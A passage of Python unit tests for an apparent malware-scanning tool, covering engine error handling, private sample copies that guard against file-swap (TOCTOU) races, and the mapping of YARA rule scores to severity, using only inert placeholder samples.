        getattr(module, engine_cls)(settings).run(ctx)
    assert "error" in ctx.details[key]


def test_orchestrator_marks_errored_engine_not_ran(settings):
    from cleancore.core.engine import Engine
    from cleancore.core.orchestrator import Analyzer

    class Failing(Engine):
        name = "failing"
        content_engine = True

        def run(self, ctx):
            raise EngineError("tool timed out")

    class Fine(Engine):
        name = "fine"
        content_engine = True

        def run(self, ctx):
            return []

    result = Analyzer(settings, engines=[Failing(settings), Fine(settings)]).analyze_bytes(b"inert", "x.bin")
    st = {e.name: e for e in result.engines}
    assert st["failing"].ran is False and st["failing"].detail.startswith("error:")
    assert "tool timed out" in st["failing"].detail
    assert st["fine"].ran is True
    assert any(f.source == "failing" and f.category == ThreatCategory.MALFORMED for f in result.findings)


# -------------------------------------------------------------- private sample copy / TOCTOU (finding #11)


def test_path_engines_get_private_copy_not_user_path(settings, tmp_path):
    from cleancore.core.engine import Engine
    from cleancore.core.orchestrator import Analyzer

    original = make_pe()
    user_file = tmp_path / "user dir" / "invoice.pdf.exe"
    user_file.parent.mkdir()
    user_file.write_bytes(original)
    seen: dict = {}

    class PathEngine(Engine):
        name = "pathtool"
        content_engine = False

        def run(self, ctx):
            # an attacker swaps the user's file after it was hashed: the engine must not see it
            user_file.write_bytes(b"MZ swapped content")
            seen["path"] = ctx.path
            seen["bytes"] = ctx.path.read_bytes()
            return []

    result = Analyzer(settings, engines=[PathEngine(settings)]).analyze_path(user_file)
    assert seen["path"] != user_file and seen["path"].name == "sample.exe"
    assert seen["bytes"] == original
    assert not seen["path"].exists() and not seen["path"].parent.exists()  # removed afterwards
    assert result.identity.path == str(user_file)
    assert result.identity.name == "invoice.pdf.exe"
    import hashlib

    assert result.identity.sha256 == hashlib.sha256(original).hexdigest()


def test_private_copy_uses_neutral_name_for_other_types(settings, tmp_path):
    from cleancore.core.engine import Engine
    from cleancore.core.orchestrator import Analyzer

    user_file = tmp_path / "notes.lnk"
    user_file.write_bytes(b"inert text")
    seen: dict = {}

    class PathEngine(Engine):
        name = "pathtool"
        content_engine = False

        def run(self, ctx):
            seen["name"] = ctx.path.name
            return []

    Analyzer(settings, engines=[PathEngine(settings)]).analyze_path(user_file)
    assert seen["name"] == "sample.bin"
    # in-memory sub-scans still skip path-only engines
    seen.clear()
    Analyzer(settings, engines=[PathEngine(settings)]).analyze_bytes(b"inert", "a.exe")
    assert seen == {}


# ------------------------------------------------------------------------------------------ score metas


def test_user_rule_with_score_uses_score_mapping(settings, isolated_home):
    rules_dir = isolated_home / "rules"
    rules_dir.mkdir(parents=True)
    (rules_dir / "sigbase.yar").write_text(
        'rule SigBase_Style { meta: score = 80 strings: $a = "user-score-test-token" condition: $a }\n'
        'rule SigBase_Low { meta: score = 45 strings: $a = "user-score-low-token" condition: $a }',
        encoding="utf-8",
    )
    findings = {
        f.evidence["rule"]: f
        for f in yara_engine.YaraEngine(settings).run(make_ctx(b"user-score-test-token user-score-low-token", settings))
    }
    assert findings["SigBase_Style"].kind == "detection" and findings["SigBase_Style"].severity == Severity.HIGH
    assert findings["SigBase_Low"].kind == "indicator"
    assert "pack" not in findings["SigBase_Style"].evidence  # loose user rules are not packs


def test_builtin_and_unscored_user_rules_keep_previous_mapping():
    assert yara_engine.classify_rule({}, third_party=False) == ("indicator", Severity.MEDIUM, 0.6)
    kind, sev, conf = yara_engine.classify_rule({"kind": "detection", "severity": "high"}, third_party=False)
    assert (kind, sev, conf) == ("detection", Severity.HIGH, 0.6)


def test_yara_detail_mentions_missing_rule_packs(settings):
    ok, _v, detail = yara_engine.YaraEngine(settings).available()
    assert ok and "no third-party rule packs" in detail
